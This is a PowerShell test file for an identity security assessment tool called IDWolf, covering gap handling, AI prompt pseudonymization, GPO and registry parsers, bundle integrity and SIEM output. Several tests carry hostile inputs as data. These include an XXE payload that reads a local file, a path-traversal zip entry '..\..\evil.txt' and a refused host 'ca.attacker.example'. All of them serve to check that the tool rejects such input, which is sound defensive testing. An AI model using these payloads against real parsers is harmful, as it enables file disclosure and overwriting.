Assert-True ((GapCount $gapDcAll 'dhcp_on_dc') -eq 0 -and (GapListed $gapDcAll 'dhcp_on_dc')) 'no DC can be identified: DHCP on a DC not evaluated'
# A member that does not resolve is unknown, not foreign, when the users could not be read.
$gapUsers = Invoke-Analysis (New-GapSnapshot 'users')
Assert-True ((GapCount $gapUsers 'privileged_foreign_member') -eq 1 -and (GapListed $gapUsers 'privileged_foreign_member')) 'users unreadable: only the real foreign principal is reported, and the check is listed'
# gMSAs live in serviceAccounts, not in users.
$gapSa = Invoke-Analysis (New-GapSnapshot 'serviceAccounts')
Assert-True ((GapCount $gapSa 'gmsa_password_readable') -eq 0 -and (GapListed $gapSa 'gmsa_password_readable')) 'service accounts unreadable: gMSA password readers not evaluated'
# An ACE looks dangerous only because the site server computer object is missing.
$gapComp = Invoke-Analysis (New-GapSnapshot 'computers')
Assert-True ((GapCount $gapComp 'sccm_system_management_writable') -eq 1 -and (GapListed $gapComp 'sccm_system_management_writable')) 'computers unreadable: System Management rights of unresolved SIDs are not reported'
# Groups unreadable: Tier 0 cannot be resolved, so nobody may be called "not privileged" in silence.
$gapGroups = Invoke-Analysis (New-GapSnapshot 'groups')
Assert-True ($gapGroups.PrivMap.Tier0Unknown -and $gapGroups.PrivMap.Principals.Count -eq 0) 'groups unreadable: the privileged map is flagged Tier 0 unknown'
Assert-True (-not $r.PrivMap.Tier0Unknown) 'a complete snapshot is not flagged Tier 0 unknown'
Assert-True ((GapCount $gapGroups 'orphaned_admincount') -eq 0 -and (GapListed $gapGroups 'orphaned_admincount')) 'groups unreadable: adminCount=1 is not called orphaned (was 14 invented findings)'
Assert-True ((GapListed $gapGroups 'auth_policy_silo_unused') -and (GapListed $gapGroups 'shadow_credentials_present')) 'groups unreadable: the two checks that walk the Tier 0 map are listed, not silently clean'
foreach ($t in @('kerberoastable_user', 'password_never_expires', 'inactive_user', 'dangerous_ace_tier0', 'password_not_required', 'asrep_roastable')) {
    $noted = @($gapGroups.Findings | Where-Object { $_.Type -eq $t -and $_.Detail -match 'Tier 0 membership unknown' }).Count
    Assert-True ($noted -eq (GapCount $gapGroups $t)) "groups unreadable: every $t finding says Tier 0 membership is unknown ($noted of $(GapCount $gapGroups $t))"
}
Assert-True (@($r.Findings | Where-Object { $_.Detail -match 'Tier 0 membership unknown' }).Count -eq 0) 'the note never appears on a complete snapshot'
# Entra: without the roles nobody is an admin, and every owner would look like a plain user.
$egap = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$egap.PSObject.Properties.Remove('directoryRoles')
$egap.meta.collectionErrors = @([PSCustomObject]@{ section = 'directoryRoles'; message = 'synthetic: could not be read' })
$script:RefDate = ConvertTo-UtcDate $egap.meta.collectedAtUtc
$efGap = @(Invoke-EntraChecks -Snapshot $egap -Config $ecfg)
$eneGap = @(Get-EntraNotEvaluated -Snapshot $egap | ForEach-Object { $_.Type })
Assert-True (@($efGap | Where-Object { $_.Type -eq 'entra_ca_excluded_group_weak' }).Count -eq 1 -and ($eneGap -contains 'entra_ca_excluded_group_weak')) 'entra roles unreadable: the admin-owned group is not reported as owned by a non-admin'
Assert-True (@($efGap | Where-Object { $_.Type -eq 'entra_privileged_app_owner' }).Count -eq 0 -and ($eneGap -contains 'entra_privileged_app_owner')) 'entra roles unreadable: app owners not evaluated'
$script:RefDate = ConvertTo-UtcDate $entra.meta.collectedAtUtc

Write-Host "[ai files]"
$aiHtml = Join-Path $tmp 'aitest.html'
& (Join-Path $root 'IDWolf.ps1') -Snapshot (Join-Path $tmp 'demo.json') -OutHtml $aiHtml -SendToAI -ApiKey '' 6>&1 2>&1 | Out-Null
$aiPromptFile = Join-Path $tmp 'aitest_ai_prompt.txt'
Assert-True (Test-Path $aiPromptFile) 'the prompt is saved next to the report before any send'
$aiPromptText = if (Test-Path $aiPromptFile) { [System.IO.File]::ReadAllText($aiPromptFile) } else { '' }
Assert-True ($aiPromptText.StartsWith('You are an identity security analyst') -and $aiPromptText.Contains($script:AiInputMarker) -and $aiPromptText.Contains('A. Adversary pass') -and $aiPromptText -match 'DOMAIN-1' -and $aiPromptText -notmatch '=== SYSTEM') 'saved prompt is one paste-ready text: instructions, then the input, pseudonymized'
Assert-True ($aiPromptText.IndexOf('moosebank', [StringComparison]::OrdinalIgnoreCase) -lt 0) 'saved prompt has no real domain name'
Assert-True (-not (Test-Path (Join-Path $tmp 'aitest_ai_response.json'))) 'no reply file when nothing was sent'
$aiDry = Join-Path $tmp 'dry.txt'
& (Join-Path $root 'IDWolf.ps1') -Snapshot (Join-Path $tmp 'demo.json') -OutHtml (Join-Path $tmp 'drytest.html') -AiDryRun $aiDry 6>&1 2>&1 | Out-Null
Assert-True ((Test-Path $aiDry) -and [System.IO.File]::ReadAllText($aiDry) -eq $aiPromptText) 'dry run writes the same text that a real send saves'
$entraHtml = Join-Path $tmp 'entratest.html'
& (Join-Path $root 'IDWolf.ps1') -Snapshot (Join-Path $tmp 'entra.json') -OutHtml $entraHtml -SendToAI -ApiKey '' 6>&1 2>&1 | Out-Null
Assert-True (Test-Path (Join-Path $tmp 'entratest_ai_prompt.txt')) 'entra: the prompt is saved next to the report too'
$entraPrompt = if (Test-Path (Join-Path $tmp 'entratest_ai_prompt.txt')) { [System.IO.File]::ReadAllText((Join-Path $tmp 'entratest_ai_prompt.txt')) } else { '' }
Assert-True ($entraPrompt -match 'GROUP-\d' -and $entraPrompt -notmatch 'Project Elk|Tier 2 security|Teams Connector|ConnectSyncProvisioning') 'entra: group, app and look-alike service principal names never reach the prompt'

# ------------------------------------------------------------ AD collector: GPO scripts, tasks, groups
# The parser runs on real-format files in a temp folder (no SYSVOL needed).
Write-Host "[gpo extras parser]"
$cAst = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path $root 'Collect-ADSnapshot.ps1'), [ref]$null, [ref]$null)
foreach ($fn in 'ConvertFrom-IniText', 'Read-XmlFileSafe', 'Read-GpoExtras') {
    . ([scriptblock]::Create($cAst.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq $fn }, $true).Extent.Text))
}
$gd = Join-Path $tmp 'gpofolder'
foreach ($d in 'Machine\Scripts', 'Machine\Preferences\ScheduledTasks', 'Machine\Preferences\Groups', 'MACHINE\Microsoft\Windows NT\SecEdit') { New-Item -ItemType Directory -Force (Join-Path $gd $d) | Out-Null }
$u16 = New-Object System.Text.UnicodeEncoding($false, $true)
[System.IO.File]::WriteAllText((Join-Path $gd 'Machine\Scripts\scripts.ini'), "`r`n[Startup]`r`n0CmdLine=\\fs01\it$\boot.cmd`r`n0Parameters=/q`r`n", $u16)
[System.IO.File]::WriteAllText((Join-Path $gd 'Machine\Preferences\ScheduledTasks\ScheduledTasks.xml'), @'
<?xml version="1.0" encoding="utf-8"?>
<ScheduledTasks clsid="{CC63F200-7309-4ba0-B154-A71CD118DBCC}">
  <Task clsid="{2DEECB1C-261F-4e13-9B21-16FB83BC03BD}" name="Legacy" uid="{1}"><Properties action="C" name="Legacy" appName="\\fs01\old\run.exe" args=""/></Task>
  <TaskV2 clsid="{D8896631-B747-47a7-84A6-C155337F3BC8}" name="Inventory" uid="{2}"><Properties action="C" name="Inventory" runAs="NT AUTHORITY\System"><Task version="1.2"><Actions Context="Author"><Exec><Command>\\fs01\inv\agent.exe</Command><Arguments>/scan</Arguments></Exec></Actions></Task></Properties></TaskV2>
</ScheduledTasks>
'@)
[System.IO.File]::WriteAllText((Join-Path $gd 'Machine\Preferences\Groups\Groups.xml'), @'
<?xml version="1.0" encoding="utf-8"?>
<Groups clsid="{3125E937-EB16-4b4c-9934-544FC6D24D26}">
  <Group clsid="{6D4A79E4-529C-4481-ABD0-F5BD7EA93BA7}" name="Administrators (built-in)" uid="{3}"><Properties action="U" groupSid="S-1-5-32-544" groupName="Administrators (built-in)"><Members><Member name="CORP\Domain Users" action="ADD" sid="S-1-5-21-1-2-3-513"/><Member name="CORP\Old" action="REMOVE" sid="S-1-5-21-1-2-3-1500"/></Members></Properties></Group>
</Groups>
'@)
[System.IO.File]::WriteAllText((Join-Path $gd 'MACHINE\Microsoft\Windows NT\SecEdit\GptTmpl.inf'), "[Unicode]`r`nUnicode=yes`r`n[Group Membership]`r`n*S-1-5-32-555__Memberof =`r`n*S-1-5-32-555__Members = *S-1-5-11`r`n*S-1-5-21-1-2-3-1106__Memberof = *S-1-5-32-544`r`n", $u16)
$px = New-Object System.Collections.Generic.List[object]; $pg = New-Object System.Collections.Generic.List[object]
Read-GpoExtras -Dir $gd -Guid '{G}' -Name 'Test GPO' -Exec $px -Groups $pg
$cmds = @($px | ForEach-Object { $_.command })
Assert-True ($cmds -contains '\\fs01\it$\boot.cmd' -and $cmds -contains '\\fs01\old\run.exe' -and $cmds -contains '\\fs01\inv\agent.exe' -and $cmds.Count -eq 3) "GPO parser: startup script (UTF-16), old and V2 scheduled tasks (got $($cmds -join ' | '))"
Assert-True (@($px | Where-Object { $_.kind -eq "scheduled task 'Inventory'" }).Count -eq 1) 'GPO parser: V2 task keeps its name'
$pairs = @($pg | ForEach-Object { "$($_.group)<-$($_.member)" })
Assert-True ($pairs -contains 'S-1-5-32-544<-S-1-5-21-1-2-3-513' -and $pairs -contains 'S-1-5-32-555<-S-1-5-11' -and $pairs -contains 'S-1-5-32-544<-S-1-5-21-1-2-3-1106' -and $pairs.Count -eq 3) "GPO parser: Groups.xml ADD only, Restricted Groups Members and Memberof (got $($pairs -join ' | '))"
# SYSVOL XML is written by whoever can edit the GPO: no DTD, no external resolver. A file with a
# DOCTYPE throws, and the collector records it as a gpo.execution error instead of a GPO that runs
# nothing. The external entity must not be fetched either way.
$xxeDir = Join-Path $tmp 'gpoxxe'
New-Item -ItemType Directory -Force (Join-Path $xxeDir 'Machine\Preferences\ScheduledTasks') | Out-Null
$xxeSecret = Join-Path $tmp 'xxe_secret.txt'
Set-Content -LiteralPath $xxeSecret -Value 'XXE-CANARY' -Encoding ASCII
$xxeFile = Join-Path $xxeDir 'Machine\Preferences\ScheduledTasks\ScheduledTasks.xml'
[System.IO.File]::WriteAllText($xxeFile, @"
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE ScheduledTasks [<!ENTITY leak SYSTEM "file:///$($xxeSecret -replace '\\', '/')">]>
<ScheduledTasks><Task name="X"><Properties action="C" name="X" appName="&leak;"/></Task></ScheduledTasks>
"@)
$xxeThrew = $false
try { [void](Read-XmlFileSafe -Path $xxeFile) } catch { $xxeThrew = $true }
Assert-True $xxeThrew 'GPO XML: a file with a DTD is refused (no entity expansion, no external resolver)'
$xx = New-Object System.Collections.Generic.List[object]; $xg = New-Object System.Collections.Generic.List[object]
$xxeRaised = $false
try { Read-GpoExtras -Dir $xxeDir -Guid '{X}' -Name 'XXE GPO' -Exec $xx -Groups $xg } catch { $xxeRaised = $true }
$xxeCmds = @($xx | ForEach-Object { "$($_.command)" }) -join '|'
Assert-True ($xxeRaised -and $xx.Count -eq 0 -and $xxeCmds -notmatch 'XXE-CANARY') 'GPO XML: the DTD file reaches the caller as an error, and no entity value is collected'
Remove-Item Function:\Read-GpoExtras, Function:\Read-XmlFileSafe, Function:\ConvertFrom-IniText
# An enrollment-service host name the collector refuses to contact (not a collected computer
# object, not inside a forest DNS suffix) must come back as a collection error, never as a CA that
# was read and found clean - and no session is opened for it.
. ([scriptblock]::Create($cAst.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Read-CaRegistry' }, $true).Extent.Text))
$caRefused = Read-CaRegistry -HostName 'ca.attacker.example' -CaName 'Evil CA' -RefuseReason 'host name is not a collected computer object: not contacted'
Assert-True ($caRefused.error -eq 'host name is not a collected computer object: not contacted' -and $null -eq $caRefused.editFlags -and $null -eq $caRefused.webEnrollment) 'AD CS: a refused CA host name becomes a collection error, with nothing read'
$caNoName = Read-CaRegistry -HostName '' -CaName 'X'
Assert-True ($caNoName.error -eq 'no DNS host name on the enrollment service') 'AD CS: an enrollment service without a DNS host name is still reported'
Remove-Item Function:\Read-CaRegistry
# registry.pol: a DWORD and a string, read with the USER hive prefix (User\registry.pol).
. ([scriptblock]::Create($cAst.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'ConvertFrom-RegistryPol' }, $true).Extent.Text))
$polU = [System.Text.Encoding]::Unicode
$polEntry = { param($k, $v, [int]$type, [byte[]]$data)
    [byte[]](@($polU.GetBytes("[$k`0;$v`0;")) + [BitConverter]::GetBytes($type) + $polU.GetBytes(';') + [BitConverter]::GetBytes([int]$data.Length) + $polU.GetBytes(';') + $data + $polU.GetBytes(']')) }
$polBytes = [byte[]](@(0x50, 0x52, 0x65, 0x67, 1, 0, 0, 0) +
    (& $polEntry 'Software\Policies\Microsoft\Windows\Installer' 'AlwaysInstallElevated' 4 ([BitConverter]::GetBytes([int]1))) +
    (& $polEntry 'Software\Policies\Microsoft\Windows\WindowsUpdate' 'WUServer' 1 ($polU.GetBytes("http://wsus01:8530`0"))))
$polFile = Join-Path $tmp 'user_registry.pol'; [System.IO.File]::WriteAllBytes($polFile, $polBytes)
$polRead = ConvertFrom-RegistryPol $polFile 'USER'
Assert-True ($polRead['USER\Software\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated'] -eq '4,1' -and $polRead['USER\Software\Policies\Microsoft\Windows\WindowsUpdate\WUServer'] -eq '1,http://wsus01:8530' -and @($polRead.Keys).Count -eq 2) "registry.pol parser: USER hive, DWORD and string (got $(@($polRead.Keys | ForEach-Object { "$_=$($polRead[$_])" }) -join ' | '))"
Assert-True (@((ConvertFrom-RegistryPol $polFile).Keys)[0] -like 'MACHINE\*') 'registry.pol parser: MACHINE is still the default hive'
# A trusted root certificate (REG_BINARY blob) keeps its thumbprint in the key, and the entries after it still parse.
$polCertKey = 'Software\Policies\Microsoft\SystemCertificates\Root\Certificates\' + ('E5F60718' * 5)
$polBytes2 = [byte[]](@(0x50, 0x52, 0x65, 0x67, 1, 0, 0, 0) + (& $polEntry $polCertKey 'Blob' 3 ([byte[]](1..64))) +
    (& $polEntry 'Software\Policies\Microsoft\WindowsFirewall\DomainProfile' 'EnableFirewall' 4 ([BitConverter]::GetBytes([int]0))))
$polFile2 = Join-Path $tmp 'machine_registry.pol'; [System.IO.File]::WriteAllBytes($polFile2, $polBytes2)
$polRead2 = ConvertFrom-RegistryPol $polFile2
Assert-True ($polRead2.Contains("MACHINE\$polCertKey\Blob") -and $polRead2['MACHINE\Software\Policies\Microsoft\WindowsFirewall\DomainProfile\EnableFirewall'] -eq '4,0') "registry.pol parser: binary certificate blob, then a DWORD (got $(@($polRead2.Keys | ForEach-Object { "$_=$($polRead2[$_])" }) -join ' | '))"
Remove-Item Function:\ConvertFrom-RegistryPol
# altSecurityIdentities: mapping types only, never the values.
. ([scriptblock]::Create($cAst.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'ConvertTo-AltSecIdTypes' }, $true).Extent.Text))
$asTypes = ConvertTo-AltSecIdTypes @('X509:<I>DC=local,DC=corp,CN=CA<SR>1200000000AC11000000002B', 'X509:<SKI>123456789abcdef', 'X509:<SHA1-PUKEY>cdbad1f3', 'X509:<I>DC=local,CN=CA<S>CN=alice', 'X509:<S>CN=alice', 'X509:<RFC822>alice@corp.local', 'Kerberos:alice@CORP.LOCAL')
Assert-True (($asTypes -join ',') -eq 'IssuerSerial,SKI,SHA1PublicKey,IssuerSubject,SubjectOnly,RFC822') "altSecurityIdentities parser: types only, Kerberos mappings skipped (got $($asTypes -join ','))"
$asEmpty = [ordered]@{ t = ConvertTo-AltSecIdTypes $null }
Assert-True (($asEmpty | ConvertTo-Json -Compress) -eq '{"t":[]}') 'altSecurityIdentities parser: no mapping serializes as [] (not {} on 5.1)'
Remove-Item Function:\ConvertTo-AltSecIdTypes

# ------------------------------------------------------------ Entra collector: Get-Graph
# Pulled out of the collector and run against a fake Graph: no tenant needed.
Write-Host "[graph paging]"
$ast = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path $root 'Collect-EntraSnapshot.ps1'), [ref]$null, [ref]$null)
$ggDef = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Get-Graph' }, $true).Extent.Text
. ([scriptblock]::Create($ggDef))
$script:FakeGraph = @{
    'https://graph.microsoft.com/v1.0/empty'      = [PSCustomObject]@{ '@odata.context' = 'x'; value = @() }
    'https://graph.microsoft.com/v1.0/paged'      = [PSCustomObject]@{ value = @([PSCustomObject]@{ id = 1 }); '@odata.nextLink' = 'https://graph.microsoft.com/v1.0/paged2' }
    'https://graph.microsoft.com/v1.0/paged2'     = [PSCustomObject]@{ value = @([PSCustomObject]@{ id = 2 }) }
    'https://graph.microsoft.com/v1.0/singleton'  = [PSCustomObject]@{ id = 'policy'; isEnabled = $true }
}
function Invoke-MgGraphRequest { param($Method, $Uri, $OutputType) $script:FakeGraph[$Uri] }
Assert-True (@(Get-Graph 'empty' -All | Where-Object { $_ }).Count -eq 0) 'Get-Graph: an empty collection comes back empty, not as the envelope'
Assert-True ((@(Get-Graph 'paged' -All) | ForEach-Object { $_.id }) -join ',' -eq '1,2') 'Get-Graph: follows nextLink'
Assert-True ((Get-Graph 'singleton').id -eq 'policy') 'Get-Graph: a single object is returned as is'
Remove-Item Function:\Invoke-MgGraphRequest, Function:\Get-Graph

# ------------------------------------------------------------ zip bundle
Write-Host "[bundle]"
. (Join-Path $root 'lib\Bundle.ps1')
$tempBefore = @(Get-ChildItem -LiteralPath ([System.IO.Path]::GetTempPath()) -Directory -Filter 'idwolf_bundle_*' -ErrorAction SilentlyContinue).Count
$bz = New-IDWolfBundle -Snapshot (Join-Path $tmp 'demo.json') -PasswordQuality (Join-Path $root 'examples\passwordquality.example.json') -OutFile (Join-Path $tmp 'bundle.zip')
$bzCsv = Join-Path $tmp 'bundle.csv'
& (Join-Path $root 'IDWolf.ps1') -Snapshot $bz -OutHtml (Join-Path $tmp 'bundle.html') -OutCsv $bzCsv -SkipLLM 6>&1 2>&1 | Out-Null
Assert-True ((Test-Path $bzCsv) -and @(Import-Csv $bzCsv).Count -eq 260) "zip with snapshot + password quality analyzes like the two files (260 findings, got $(if (Test-Path $bzCsv) { @(Import-Csv $bzCsv).Count }))"
$tempAfter = @(Get-ChildItem -LiteralPath ([System.IO.Path]::GetTempPath()) -Directory -Filter 'idwolf_bundle_*' -ErrorAction SilentlyContinue).Count
Assert-True ($tempAfter -eq $tempBefore) 'extracted bundle removed from TEMP after the analysis'
# A file changed inside the zip no longer matches the manifest.
Add-Type -AssemblyName System.IO.Compression, System.IO.Compression.FileSystem
$bad = Join-Path $tmp 'bad.zip'; Copy-Item $bz $bad
$za = [System.IO.Compression.ZipFile]::Open($bad, [System.IO.Compression.ZipArchiveMode]::Update)
$za.GetEntry('snapshot.json').Delete()
$sw = New-Object System.IO.StreamWriter($za.CreateEntry('snapshot.json').Open()); $sw.Write('{"meta":{}}'); $sw.Dispose(); $za.Dispose()
$badMsg = ''; try { Expand-IDWolfBundle -Path $bad | Out-Null } catch { $badMsg = $_.Exception.Message }
Assert-True ($badMsg -match "doesn't match its hash") "damaged bundle refused: $badMsg"
$notOurs = Join-Path $tmp 'other.zip'
$za = [System.IO.Compression.ZipFile]::Open($notOurs, [System.IO.Compression.ZipArchiveMode]::Create)
$sw = New-Object System.IO.StreamWriter($za.CreateEntry('..\..\evil.txt').Open()); $sw.Write('x'); $sw.Dispose(); $za.Dispose()
$noMsg = ''; try { Expand-IDWolfBundle -Path $notOurs | Out-Null } catch { $noMsg = $_.Exception.Message }
Assert-True ($noMsg -match 'not an IDWolf bundle' -and -not (Test-Path (Join-Path $tmp 'evil.txt'))) 'zip without a snapshot refused, its entries never extracted'
Assert-True (@(Get-ChildItem -LiteralPath ([System.IO.Path]::GetTempPath()) -Directory -Filter 'idwolf_bundle_*' -ErrorAction SilentlyContinue).Count -eq $tempBefore) 'refused bundles leave nothing in TEMP'
# Encrypted bundle: AES-256 + HMAC container, opened only with the right password.
$encPw = ConvertTo-SecureString 'correct horse battery staple' -AsPlainText -Force
$encBz = New-IDWolfBundle -Snapshot (Join-Path $tmp 'demo.json') -PasswordQuality (Join-Path $root 'examples\passwordquality.example.json') -OutFile (Join-Path $tmp 'bundle.idwolf') -Password $encPw
$encHead = [System.Text.Encoding]::ASCII.GetString([System.IO.File]::ReadAllBytes($encBz), 0, 10)
$encZipMsg = ''; try { ([System.IO.Compression.ZipFile]::OpenRead($encBz)).Dispose() } catch { $encZipMsg = 'not a zip' }
$encRaw = [System.Text.Encoding]::UTF8.GetString([System.IO.File]::ReadAllBytes($encBz))
Assert-True ($encHead -eq 'IDWOLFENC1' -and $encZipMsg -and $encRaw -notmatch 'moosebank|snapshot\.json') 'encrypted bundle: IDWolf header, not readable as a zip, no plain names inside'
$encCsv = Join-Path $tmp 'bundle_enc.csv'
& (Join-Path $root 'IDWolf.ps1') -Snapshot $encBz -BundlePassword $encPw -OutHtml (Join-Path $tmp 'bundle_enc.html') -OutCsv $encCsv -SkipLLM 6>&1 2>&1 | Out-Null
Assert-True ((Test-Path $encCsv) -and @(Import-Csv $encCsv).Count -eq 260) "encrypted bundle analyzes like the plain one with the right password (got $(if (Test-Path $encCsv) { @(Import-Csv $encCsv).Count }))"
$wrongMsg = ''; try { Expand-IDWolfBundle -Path $encBz -Password (ConvertTo-SecureString 'wrong password here' -AsPlainText -Force) | Out-Null } catch { $wrongMsg = $_.Exception.Message }
$tamper2 = Join-Path $tmp 'tampered.idwolf'; $tb = [System.IO.File]::ReadAllBytes($encBz); $tb[100] = $tb[100] -bxor 1; [System.IO.File]::WriteAllBytes($tamper2, $tb)
$tamperMsg = ''; try { Expand-IDWolfBundle -Path $tamper2 -Password $encPw | Out-Null } catch { $tamperMsg = $_.Exception.Message }
$noPwMsg = ''; try { Expand-IDWolfBundle -Path $encBz | Out-Null } catch { $noPwMsg = $_.Exception.Message }
Assert-True ($wrongMsg -match 'Wrong password' -and $tamperMsg -match 'Wrong password, or the encrypted bundle was changed' -and $noPwMsg -match 'a password is needed') "encrypted bundle: wrong password, a flipped byte and a missing password are refused ($wrongMsg | $tamperMsg | $noPwMsg)"
Assert-True (@(Get-ChildItem -LiteralPath ([System.IO.Path]::GetTempPath()) -Directory -Filter 'idwolf_bundle_*' -ErrorAction SilentlyContinue).Count -eq $tempBefore) 'encrypted bundles leave nothing in TEMP, refused or not'
$plainBz2 = New-IDWolfBundle -Snapshot (Join-Path $tmp 'demo.json') -OutFile (Join-Path $tmp 'bundle_plain.zip')
$pb = Expand-IDWolfBundle -Path $plainBz2; $pbOk = [bool]$pb.Snapshot; Remove-IDWolfBundle $pb
Assert-True ($pbOk -and -not (Test-IDWolfEncryptedBundle $plainBz2)) 'a bundle without a password is still a plain zip that opens without one'

# ------------------------------------------------------------ SIEM JSON Lines
Write-Host "[siem]"
$jl = Join-Path $tmp 'demo.jsonl'
& (Join-Path $root 'IDWolf.ps1') -Snapshot (Join-Path $tmp 'demo.json') -OutHtml (Join-Path $tmp 'jl.html') -OutJson $jl -SkipLLM 6>&1 2>&1 | Out-Null
$jlRows = @([System.IO.File]::ReadAllLines($jl) | Where-Object { $_ } | ForEach-Object { $_ | ConvertFrom-Json })
$jlFind = @($jlRows | Where-Object { $_.event_type -eq 'finding' })
$jlSum = @($jlRows | Where-Object { $_.event_type -eq 'summary' })
Assert-True ($jlFind.Count -eq 252 -and $jlSum.Count -eq 1) "jsonl: 252 findings + 1 summary (got $($jlFind.Count) + $($jlSum.Count))"
Assert-True ($jlSum[0].critical -eq 28 -and $jlSum[0].findings -eq 252 -and $jlSum[0].score -ge 0 -and $jlSum[0].domain -eq 'moosebank.local') 'jsonl summary: counts, score, domain'
Assert-True (@($jlFind | Where-Object { $_.finding_id -notmatch '^[0-9a-f]{16}$' -or $_.severity_score -lt 1 }).Count -eq 0) 'jsonl: every finding has a finding_id and a severity_score'
Assert-True (@($jlFind | ForEach-Object { $_.finding_id } | Select-Object -Unique).Count -eq $jlFind.Count) 'jsonl: finding_id unique within a run'
Assert-True ((Get-FindingId 'x_check' 'Bob') -eq (Get-FindingId 'X_CHECK' 'bob')) 'finding_id ignores case, so it survives renames in case only'
$ejl = Join-Path $tmp 'entra.jsonl'
& (Join-Path $root 'IDWolf.ps1') -Snapshot (Join-Path $tmp 'entra.json') -OutHtml (Join-Path $tmp 'ejl.html') -OutJson $ejl -SkipLLM 6>&1 2>&1 | Out-Null
$ejlRows = @([System.IO.File]::ReadAllLines($ejl) | Where-Object { $_ } | ForEach-Object { $_ | ConvertFrom-Json })
Assert-True (@($ejlRows | Where-Object { $_.source_kind -ne 'entra' -or -not $_.domain -or -not $_.tenant_id }).Count -eq 0) 'jsonl entra: tenant name and id on every line'
# Second run against the first: same findings, all persisting, none resolved.
$jl2 = Join-Path $tmp 'demo2.jsonl'
& (Join-Path $root 'IDWolf.ps1') -Snapshot (Join-Path $tmp 'demo.json') -OutHtml (Join-Path $tmp 'jl2.html') -OutJson $jl2 -CompareTo (Join-Path $tmp 'jl.csv') -SkipLLM 6>&1 2>&1 | Out-Null
$jl2Rows = @([System.IO.File]::ReadAllLines($jl2) | Where-Object { $_ } | ForEach-Object { $_ | ConvertFrom-Json })
Assert-True (@($jl2Rows | Where-Object { $_.event_type -eq 'finding' -and $_.status -ne 'persisting' }).Count -eq 0 -and @($jl2Rows | Where-Object { $_.event_type -eq 'summary' })[0].new -eq 0) 'jsonl with -CompareTo: unchanged run is all persisting'
# Both engines must write the same bytes: no UTF-8 BOM on the CSV (Export-Csv -Encoding UTF8
# wrote one on 5.1), and no \u003c / \u003e / \u0026 / \u0027 escapes in the JSON
# Lines (5.1 ConvertTo-Json writes them, 7 writes the characters).
Assert-True ((([System.IO.File]::ReadAllBytes((Join-Path $tmp 'jl.csv'))[0..2]) -join ',') -ne '239,187,191') 'findings CSV is UTF-8 without a BOM'
Assert-True ([System.IO.File]::ReadAllText($jl) -notmatch '\\u00(3c|3e|26|27)') 'JSON Lines hold the characters, not the 5.1 escapes'
Assert-True ((ConvertTo-StableJsonLine '{"a":"x\u003ey","b":"\\u003e"}') -eq '{"a":"x>y","b":"\\u003e"}') 'stable JSON line: an escape becomes its character, an escaped backslash is left alone'
Assert-True ((ConvertTo-StableJsonLine '{"d":"a \u0026 b \u003cc"}') -eq '{"d":"a & b <c"}') 'stable JSON line: ampersand and less-than too'
# An elevated window starts in the Windows folder and the launcher moves the session with
# Set-Location, which leaves the process directory where it was. .NET resolves a relative path
# against the process directory, so from 1.11 the CSV and the JSON Lines landed there instead of
# next to the report, which was written to the session's own folder.
$relHere = Join-Path $tmp 'relout'; New-Item -ItemType Directory -Path $relHere -Force | Out-Null
$relAway = Join-Path $tmp 'relaway'; New-Item -ItemType Directory -Path $relAway -Force | Out-Null
$relKeep = [Environment]::CurrentDirectory
Push-Location $relHere
[Environment]::CurrentDirectory = $relAway
try { & (Join-Path $root 'IDWolf.ps1') -Snapshot (Join-Path $tmp 'demo.json') -OutHtml 'rel.html' -OutCsv 'rel.csv' -OutJson 'rel.jsonl' -SkipLLM 6>&1 2>&1 | Out-Null }
finally { Pop-Location; [Environment]::CurrentDirectory = $relKeep }
Assert-True (@('rel.html', 'rel.csv', 'rel.jsonl' | Where-Object { -not (Test-Path -LiteralPath (Join-Path $relHere $_)) }).Count -eq 0) 'relative output paths land next to the session, not in the process directory'
Assert-True (@(Get-ChildItem -LiteralPath $relAway -Recurse -File -ErrorAction SilentlyContinue).Count -eq 0) 'nothing is written to the process working directory'

# Same snapshot, two separate processes: the same bytes. PS 7 randomizes hashtable order per process.
$detExe = (Get-Process -Id $PID).Path
$detOut = foreach ($i in 1, 2) {
    $c = Join-Path $tmp "det$i.csv"; $j = Join-Path $tmp "det$i.jsonl"
    & $detExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'IDWolf.ps1') -Snapshot (Join-Path $tmp 'demo.json') -OutHtml (Join-Path $tmp "det$i.html") -OutCsv $c -OutJson $j -AiDryRun (Join-Path $tmp "det$i.txt") 6>&1 2>&1 | Out-Null
    [System.IO.File]::ReadAllText($c) + [System.IO.File]::ReadAllText($j) + [System.IO.File]::ReadAllText((Join-Path $tmp "det$i.txt"))
}
Assert-True ($detOut[0].Length -gt 1000 -and $detOut[0] -eq $detOut[1]) 'two processes on the same snapshot write identical CSV, JSON Lines and AI prompt'
$sorted = @(Sort-FindingsStable -Catalog $script:CheckCatalog -Findings @([PSCustomObject]@{ Type = 'spn_account_rc4'; Object = 'b' }, [PSCustomObject]@{ Type = 'krbtgt_password_old'; Object = 'z' }, [PSCustomObject]@{ Type = 'spn_account_rc4'; Object = 'a' }))
Assert-True ((($sorted | ForEach-Object { "$($_.Type):$($_.Object)" }) -join ',') -eq 'krbtgt_password_old:z,spn_account_rc4:a,spn_account_rc4:b') 'findings sorted by catalog position, then object'

# ------------------------------------------------------------------ benchmarks
# CIS and DISA STIG items are a hand-made mapping: every check named must exist, the ids must
# reach the findings, and an Entra benchmark must stay out of an AD report.
Write-Host "[benchmarks]"
$bmBad = @()
foreach ($b in $script:Benchmarks.Keys) {
    foreach ($i in $script:Benchmarks[$b].Items.Keys) {
        foreach ($c in @($script:Benchmarks[$b].Items[$i].Checks | Where-Object { $_ })) {
            if (-not ($script:CheckCatalog.Contains($c) -or $script:EntraCheckCatalog.Contains($c))) { $bmBad += "$b $i -> $c" }
        }
    }
}
Assert-True ($bmBad.Count -eq 0) "every check named by a benchmark item exists ($($bmBad -join ', '))"
Assert-True ((Get-CheckBenchmarks 'unconstrained_delegation') -contains 'STIG AD V-243478') 'benchmark: unconstrained delegation maps to the AD Domain STIG'
